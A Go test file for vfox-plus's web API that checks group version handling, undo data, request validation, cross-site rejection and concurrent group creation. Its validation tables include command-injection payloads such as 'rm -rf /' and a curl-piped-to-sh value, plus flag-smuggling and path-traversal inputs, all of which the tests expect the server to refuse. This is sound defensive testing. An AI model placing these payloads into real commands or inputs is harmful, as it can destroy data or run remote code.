// Copyright 2026 Han Li and contributors
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//   http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package pair_test

import (
	"encoding/json"
	"net/http"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/version-fox/vfox-plus/mygo/internal/testsupport"
	"github.com/version-fox/vfox-plus/mygo/pair"
	"github.com/version-fox/vfox-plus/mygo/state"
)

// projectWith is a folder that the model lists as a project, with the project file that content is where there is one.
func projectWith(t *testing.T, model *state.EnvModel, name, content string) string {
	t.Helper()
	folder := filepath.Join(t.TempDir(), name)
	if err := os.Mkdir(folder, 0o700); err != nil {
		t.Fatal(err)
	}
	if content != "" {
		if err := os.WriteFile(filepath.Join(folder, ".vfox.toml"), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := model.Projects.Add(folder); err != nil {
		t.Fatal(err)
	}
	return folder
}

func TestWebAGroupUseSaysWhatItReplacedAndWhatItDidNotRead(t *testing.T) {
	model := testModel(t, testsupport.FixtureRunner())
	server := webServer(t, model)
	call := calling(t, server, webSession(t, server))
	read := projectWith(t, model, "read", "[tools]\nnodejs = { version = \"24.11.1\", unlink = true }\n")
	empty := projectWith(t, model, "empty", "")
	// The file cannot be read, so that what it asks for is not known, and the version is used in it all the same.
	unread := projectWith(t, model, "unread", "[tools\nnodejs = \"20\"\n")
	// A partial version of a .tool-versions, which a use would not write back, was read: it is not what was not read.
	partial := projectWith(t, model, "partial", "")
	if err := os.WriteFile(filepath.Join(partial, ".tool-versions"), []byte("nodejs 22\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if status, text := call(http.MethodPost, "/api/groups", `{"name":"g"}`); status != http.StatusOK {
		t.Fatalf("%d %s", status, text)
	}
	for _, folder := range []string{read, empty, unread, partial} {
		body, _ := json.Marshal(map[string]string{"name": "g", "path": folder})
		if status, text := call(http.MethodPut, "/api/groups/members", string(body)); status != http.StatusOK {
			t.Fatalf("%d %s", status, text)
		}
	}
	use := func(version string) pair.GroupUseDTO {
		t.Helper()
		status, text := call(http.MethodPost, "/api/groups/use", `{"name":"g","sdk":"nodejs","version":"`+version+`"}`)
		if status != http.StatusCreated {
			t.Fatalf("%d %s", status, text)
		}
		var dto pair.GroupUseDTO
		decodeJSON(t, text, &dto)
		return dto
	}
	first := use("22.21.0")
	if len(first.Tasks) != 4 {
		t.Fatalf("%+v", first.Tasks)
	}
	// The project that asked for nothing is in it with no version, which is what an unuse puts back; the one that was not read
	// is not in it, and no undo is made for it, nor for the one whose version cannot be written back, which is named apart.
	if want := map[string]string{read: "24.11.1", empty: ""}; !reflect.DeepEqual(first.Before, want) {
		t.Errorf("before: %v, want %v", first.Before, want)
	}
	if want := map[string]bool{partial: true}; !reflect.DeepEqual(first.Unwritable, want) {
		t.Errorf("unwritable: %v, want %v", first.Unwritable, want)
	}
	if want := map[string]bool{read: true}; !reflect.DeepEqual(first.Unlink, want) {
		t.Errorf("unlink: %v, want %v", first.Unlink, want)
	}
	if first.Remembered != "" {
		t.Errorf("the group held none before: %q", first.Remembered)
	}
	// What the group held before is what the undo puts back, and the second change says it.
	if second := use("24.11.1"); second.Remembered != "22.21.0" {
		t.Errorf("remembered: %q", second.Remembered)
	}
}

// The task of a use in a project says what vfox wrote in its file, which is the installed version that the name stands for, so
// that the undo of the web interface compares the file with that and not with the name.
func TestWebAUseInAProjectSaysWhatVfoxWrote(t *testing.T) {
	model := testModel(t, testsupport.FixtureRunner().PlayProjectUse("nodejs", map[string]string{"lts": "22.21.0"}))
	server := webServer(t, model)
	session := webSession(t, server)
	call := calling(t, server, session)
	folder := projectWith(t, model, "app", "")
	body, _ := json.Marshal(map[string]string{"name": "g", "path": folder})
	for _, step := range [][3]string{{http.MethodPost, "/api/groups", `{"name":"g"}`}, {http.MethodPut, "/api/groups/members", string(body)}} {
		if status, text := call(step[0], step[1], step[2]); status != http.StatusOK {
			t.Fatalf("%d %s", status, text)
		}
	}
	if status, text := call(http.MethodPost, "/api/groups/use", `{"name":"g","sdk":"nodejs","version":"lts"}`); status != http.StatusCreated {
		t.Fatalf("%d %s", status, text)
	}
	for _, task := range model.Tasks.Tasks() {
		<-task.Done()
	}
	status, text := webGet(t, server.BaseURL()+"/api/tasks", session)
	var tasks []pair.TaskDTO
	decodeJSON(t, text, &tasks)
	if status != http.StatusOK || len(tasks) != 1 || tasks[0].Status != string(state.TaskSucceeded) || tasks[0].Version != "lts" || tasks[0].Wrote != "22.21.0" {
		t.Errorf("%d %s", status, text)
	}
}

func TestWebTheVersionsOfAGroupArePutBack(t *testing.T) {
	model := testModel(t, testsupport.FixtureRunner())
	server := webServer(t, model)
	call := calling(t, server, webSession(t, server))
	if status, text := call(http.MethodPost, "/api/groups", `{"name":"web"}`); status != http.StatusOK {
		t.Fatalf("%d %s", status, text)
	}
	put := func(body string) (int, string) { return call(http.MethodPut, "/api/groups/versions", body) }
	held := func() map[string]string {
		t.Helper()
		return groupsAsTheyAre(t, call).Groups[0].Versions
	}
	status, text := put(`{"name":"web","versions":{"nodejs":"20.19.0","java":"21.0.8-tem","maven":""}}`)
	var groups pair.GroupsDTO
	decodeJSON(t, text, &groups)
	if want := map[string]string{"nodejs": "20.19.0", "java": "21.0.8-tem"}; status != http.StatusOK || !reflect.DeepEqual(groups.Groups[0].Versions, want) {
		t.Fatalf("a plugin with no version is one that the group holds none of: %d %s", status, text)
	}
	// What is put back replaces what the group holds, and the name of the group is found as the other routes find it.
	if status, text = put(`{"name":"WEB","versions":{"nodejs":"22.21.0"}}`); status != http.StatusOK || !reflect.DeepEqual(held(), map[string]string{"nodejs": "22.21.0"}) {
		t.Fatalf("%d %s", status, text)
	}
	for name, c := range map[string]struct{ body, code string }{
		"a plugin that is no name":      {`{"name":"web","versions":{"--evil\nflag":"1"}}`, "invalidPluginName"},
		"a version with a space":        {`{"name":"web","versions":{"nodejs":"1 2;rm -rf /"}}`, "invalidVersion"},
		"a version that a shell reads":  {`{"name":"web","versions":{"nodejs":"1.0$(curl${IFS}x|sh)"}}`, "invalidVersion"},
		"one invalid among valid ones":  {`{"name":"web","versions":{"java":"21.0.8-tem","nodejs":"-1"}}`, "invalidVersion"},
		"no versions to put back":       {`{"name":"web"}`, "missingFields"},
		"versions that are none":        {`{"name":"web","versions":null}`, "missingFields"},
		"no group":                      {`{"versions":{"nodejs":"1"}}`, "missingFields"},
		"a group that is not there":     {`{"name":"nothing","versions":{"nodejs":"1"}}`, "noSuchGroup"},
		"more than a hundred plugins":   {tooManyVersions(t, state.MaxGroupVersions+1), "invalidRequest"},
		"a body that is not an object":  {`[]`, "missingFields"},
		"a version that is not a text":  {`{"name":"web","versions":{"nodejs":1}}`, "missingFields"},
		"a version with a line feed":    {`{"name":"web","versions":{"nodejs":"1\n2"}}`, "invalidVersion"},
		"a plugin with a path in it":    {`{"name":"web","versions":{"../nodejs":"1"}}`, "invalidPluginName"},
		"a version that goes up a path": {`{"name":"web","versions":{"nodejs":"../1"}}`, "invalidVersion"},
		// The name of a plugin is what it is, and not what it is once its spaces are taken off: an empty one with a version, an empty
		// one with none (which the version blamed for nothing, or the request failed with no code), and one with a space around it.
		"a plugin with no name":                 {`{"name":"web","versions":{"":"1"}}`, "invalidPluginName"},
		"a plugin with no name and no version":  {`{"name":"web","versions":{"":""}}`, "invalidPluginName"},
		"a plugin with a space before its name": {`{"name":"web","versions":{" nodejs":"1"}}`, "invalidPluginName"},
		"a plugin with a space after its name":  {`{"name":"web","versions":{"nodejs ":""}}`, "invalidPluginName"},
		"no name among valid plugins":           {`{"name":"web","versions":{"java":"21.0.8-tem","":"1"}}`, "invalidPluginName"},
	} {
		status, text := put(c.body)
		if status < 400 || status >= 500 || !strings.Contains(text, `"code":"`+c.code+`"`) {
			t.Errorf("%s: %d %s", name, status, text)
		}
		if got := held(); !reflect.DeepEqual(got, map[string]string{"nodejs": "22.21.0"}) {
			t.Fatalf("%s: a request that is refused changes nothing: %v", name, got)
		}
	}
	// A hundred is what a group holds.
	if status, text = put(tooManyVersions(t, state.MaxGroupVersions)); status != http.StatusOK || len(held()) != state.MaxGroupVersions {
		t.Errorf("%d %.200s", status, text)
	}
	// An empty map takes every version away: what the undo of the first change of a group sends.
	if status, text = put(`{"name":"web","versions":{}}`); status != http.StatusOK || len(held()) != 0 {
		t.Errorf("%d %s", status, text)
	}
	if status, text = call(http.MethodGet, "/api/groups/versions", ""); status != http.StatusMethodNotAllowed {
		t.Errorf("%d %s", status, text)
	}
	if status, _ := send(t, http.MethodPut, server.BaseURL()+"/api/groups/versions", webSession(t, server), `{"name":"web","versions":{}}`, "https://evil.example"); status != http.StatusForbidden {
		t.Errorf("cross-site: %d", status)
	}
	if status, _ := send(t, http.MethodPut, server.BaseURL()+"/api/groups/versions", "", `{"name":"web","versions":{}}`, ""); status != http.StatusUnauthorized && status != http.StatusForbidden {
		t.Errorf("no session: %d", status)
	}
}

// tooManyVersions is the body of a request that puts back n versions of plugins of as many names.
func tooManyVersions(t *testing.T, n int) string {
	t.Helper()
	versions := map[string]string{}
	for i := 0; i < n; i++ {
		versions["plugin"+strconv.Itoa(i)] = "1"
	}
	raw, err := json.Marshal(map[string]any{"name": "web", "versions": versions})
	if err != nil {
		t.Fatal(err)
	}
	return string(raw)
}

func TestWebAGroupHoldsOnlyWhatVfoxTakesWhenItIsUsedOrPutBack(t *testing.T) {
	model := testModel(t, testsupport.FixtureRunner())
	server := webServer(t, model)
	call := calling(t, server, webSession(t, server))
	folder := projectWith(t, model, "app", "")
	if status, text := call(http.MethodPost, "/api/groups", `{"name":"web"}`); status != http.StatusOK {
		t.Fatalf("%d %s", status, text)
	}
	// The group has no project to use a version in, and what it would hold is what a command is made of all the same.
	for name, c := range map[string]struct{ body, code string }{
		"a plugin that is no name": {`{"name":"web","sdk":"--evil\nflag","version":"1"}`, "invalidPluginName"},
		"a version with a space":   {`{"name":"web","sdk":"nodejs","version":"1 2;rm -rf /"}`, "invalidVersion"},
		"a shell command":          {`{"name":"web","sdk":"nodejs","version":"1.0$(curl${IFS}x|sh)"}`, "invalidVersion"},
	} {
		if status, text := call(http.MethodPost, "/api/groups/use", c.body); status != http.StatusBadRequest || !strings.Contains(text, `"code":"`+c.code+`"`) {
			t.Errorf("%s: %d %s", name, status, text)
		}
	}
	if got := groupsAsTheyAre(t, call).Groups[0].Versions; len(got) != 0 {
		t.Fatalf("what vfox would refuse is not remembered: %v", got)
	}
	// What puts a group back is held to the same: each project once, those that are listed, the versions that vfox takes.
	back, _ := json.Marshal(map[string]any{
		"name": "back", "index": 0,
		"projects": []string{folder, folder, "/etc"},
		"versions": map[string]string{"nodejs": "20.19.0", "--evil": "1", "java": "1 2;rm -rf /"},
	})
	status, text := call(http.MethodPost, "/api/groups", string(back))
	var groups pair.GroupsDTO
	decodeJSON(t, text, &groups)
	if status != http.StatusOK || len(groups.Groups) != 2 || groups.Groups[0].Name != "back" {
		t.Fatalf("%d %s", status, text)
	}
	if got := groups.Groups[0]; len(got.Projects) != 1 || got.Projects[0].Path != folder || !reflect.DeepEqual(got.Versions, map[string]string{"nodejs": "20.19.0"}) {
		t.Errorf("%+v", got)
	}
}

func TestWebRequestsForTheSameNameOfAGroupThatComeAtOnceMakeOneGroup(t *testing.T) {
	model := testModel(t, testsupport.FixtureRunner())
	server := webServer(t, model)
	session := webSession(t, server)
	call := calling(t, server, session)
	const rounds, requests = 15, 8
	for round := 0; round < rounds; round++ {
		name := "webf" + strings.Repeat("x", round)
		var start sync.WaitGroup
		start.Add(1)
		// A request that cannot be sent is told to the test, which stops itself: a goroutine that stopped itself (t.Fatal) would leave
		// the test waiting for an answer that never comes.
		type answer struct {
			status int
			err    error
		}
		answers := make(chan answer, requests)
		for i := 0; i < requests; i++ {
			go func() {
				start.Wait()
				status, _, err := exchange(http.MethodPost, server.BaseURL()+"/api/groups", session, `{"name":"`+name+`"}`, "")
				answers <- answer{status, err}
			}()
		}
		start.Done()
		made, taken := 0, 0
		for i := 0; i < requests; i++ {
			got := <-answers
			if got.err != nil {
				t.Fatal(got.err)
			}
			switch got.status {
			case http.StatusOK:
				made++
			case http.StatusConflict:
				taken++
			default:
				t.Fatalf("%d", got.status)
			}
		}
		if made != 1 || taken != requests-1 {
			t.Fatalf("round %d: %d made the group and %d were told that the name is taken", round, made, taken)
		}
	}
	seen := map[string]bool{}
	for _, name := range namesOfGroups(groupsAsTheyAre(t, call)) {
		if seen[strings.ToLower(name)] {
			t.Fatalf("two groups are called %q", name)
		}
		seen[strings.ToLower(name)] = true
	}
	if len(seen) != rounds {
		t.Errorf("%d groups, want %d", len(seen), rounds)
	}
}
